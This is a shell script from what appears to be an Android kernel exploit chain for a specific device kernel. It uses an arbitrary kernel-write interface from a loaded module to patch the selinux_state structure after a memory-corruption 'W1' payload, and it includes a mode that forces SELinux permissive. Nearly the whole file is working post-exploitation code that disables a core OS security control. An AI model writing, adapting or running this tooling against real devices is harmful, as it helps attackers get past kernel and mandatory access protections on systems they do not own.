#!/system/bin/sh
# fix-selinux.sh -- repair the bytes the W1 selptr store dirties in
# selinux_state, and NOTHING ELSE.  It never touches the enforcing byte: the
# exploit chain needs permissive, and enabling enforcing while the other bytes
# are still garbage drops the session instantly.
#
# Field map (PJA110 5.15.197 selinux_state = 0xffffffc00b3159e0 + KASLR slide):
#   +0  enforcing            0/1   <- written by the W1 payload (page byte0=0),
#                                     NOT by this script
#   +1  checkreqprot         0     (W1 writes page byte1, always even -> bool
#                                     false; this script makes it 0)
#   +2  initialized          1     (W1 writes page byte2; the engine skips
#                                     pages whose bit16=0 -> odd -> true)
#   +3..+10 policycap[]      the W1 8-byte store overwrites +3..+7 with the
#                             page-address high bytes (dirty); this script
#                             restores the plat_sepolicy.cil baseline declared:
#        network_peer_controls(bit0), open_perms(bit1), extended_socket_class(bit2),
#        nnp_nosuid_transition(bit5)   -> 1
#        always_check_network(bit3), cgroup_seclabel(bit4),
#        genfs_seclabel_symlinks(bit6), ioctl_skip_cloexec(bit7) -> 0
#   +11..  never clobbered
#
# Address resolution (image VA; /proc/kwrite uses copy_to_kernel_nofault so any
# mapped writable kernel VA works):
#   1) explicit argument ($1, unless --off/--check);
#   2) `selinux_state` in /proc/kallsyms (root + CAP_SYSLOG);
#   3) the last `target=0x...` line of /data/local/tmp/gl-w1/gl-w1.log (the W1
#      engine prints the resolved selinux_state address).
# If none resolves, exit 1 without writing anything.
#
# /proc/kwrite takes TWO HEX DIGITS PER BYTE, SPACE SEPARATED (a bare 22-digit
# run is rejected -EINVAL).  Run after every W1, once kread_min is loaded.
MODE=""
A=""
case "${1:-}" in
  --off|--check) MODE="$1"; A="${2:-}" ;;
  "") ;;
  *) A="$1" ;;
esac
if [ -z "$A" ]; then
    A=$(awk '$3 == "selinux_state" { print "0x" $1; exit }' /proc/kallsyms 2>/dev/null)
fi
case "$A" in 0x0000000000000000|0x0|"") A="" ;; esac
if [ -z "$A" ]; then
    A=$(grep -o 'target=0x[0-9a-f]*' /data/local/tmp/gl-w1/gl-w1.log 2>/dev/null | tail -n 1 | cut -d= -f2)
fi
case "$A" in ""|0x0000000000000000|0x0)
    echo "no selinux_state address (pass it as \$1, or make /proc/kallsyms or gl-w1.log readable)"
    exit 1 ;;
esac
# selinux_state ends in 0xe0 (KASLR slide is 2MB aligned) -> +1 is 0xe1
case "$A" in
  *e0) A1="${A%e0}e1" ;;
  *)   echo "unexpected selinux_state address: $A"; exit 1 ;;
esac
echo "selinux_state=$A"
case "$MODE" in
  --off)   # force permissive (only writes +0)
      echo "$A 00" > /proc/kwrite; cat /proc/kwrite; exit 0 ;;
  --check)
      echo "$A 16" > /proc/kread; cat /proc/kread; exit 0 ;;
esac
[ -w /proc/kwrite ] || { echo "no /proc/kwrite -- insmod kread_min.ko first"; exit 1; }
echo "== before"; echo "$A 16" > /proc/kread; cat /proc/kread
# +1..+10 only; the address is offset by one byte so +0 (enforcing) is untouched
echo "== fix bytes +1..+10 (enforcing untouched)"
OUT=$(echo "$A1 00 01 01 01 01 00 00 01 00 00" > /proc/kwrite; cat /proc/kwrite)
echo "$OUT"
case "$OUT" in
  *"rc=0"*) ;;
  *) echo "write failed (no rc=0)"; exit 1 ;;
esac
echo "== after"; echo "$A 16" > /proc/kread; cat /proc/kread
echo "   expect: <enforcing> 00 01 01 01 01 00 00 01 00 00 ..."
echo "== verify from adb shell (the chroot has no /sys/fs/selinux):"
echo "   cat /sys/fs/selinux/enforce /sys/fs/selinux/checkreqprot"
echo "   for c in /sys/fs/selinux/policy_capabilities/*; do echo \$c=\$(cat \$c); done"
echo "   (expect enforce=0, checkreqprot=0, and exactly 4 caps = 1)"
echo
echo "If you EVER want enforcing back, do it by hand as the very last step, after"
echo "confirming checkreqprot/policycap above, and be ready to revert:"
echo "   echo '<selinux_state> 01' > /proc/kwrite    # enable  (may drop the session)"
echo "   sh $0 --off <<selinux_state>>               # revert instantly"
